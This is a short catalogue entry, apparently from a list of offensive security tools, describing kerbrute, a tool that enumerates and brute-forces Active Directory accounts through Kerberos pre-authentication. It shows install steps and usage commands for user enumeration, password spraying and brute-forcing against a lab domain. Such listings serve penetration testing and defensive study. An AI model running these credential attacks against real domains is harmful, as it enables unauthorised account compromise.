---
name: "kerbrute"
url: "https://github.com/ropnop/kerbrute"
tagline: "A tool to perform Kerberos pre-auth bruteforcing"
order: 6
added: 2023-01-13
---

A tool to quickly bruteforce and enumerate valid Active Directory accounts through Kerberos Pre-Authentication.

**Install: (Go)** 

```bash
go get github.com/ropnop/kerbrute
```

**Install: (Make)** 

```bash
git clone https://github.com/ropnop/kerbrute
cd kerbrute
make all
```

**Usage:** 

```bash
# User Enumeration
./kerbrute_linux_amd64 userenum -d lab.ropnop.com usernames.txt

# Password Spray
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com domain_users.txt Password123

# Brute User
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com passwords.lst thoffman

# Brute Force
./kerbrute -d lab.ropnop.com bruteforce -
```

![image](https://user-images.githubusercontent.com/100603074/212205129-e5906b50-78c5-4507-8b1e-74a6686bed14.png)

*Image used from https://matthewomccorkle.github.io/day_032_kerbrute/*
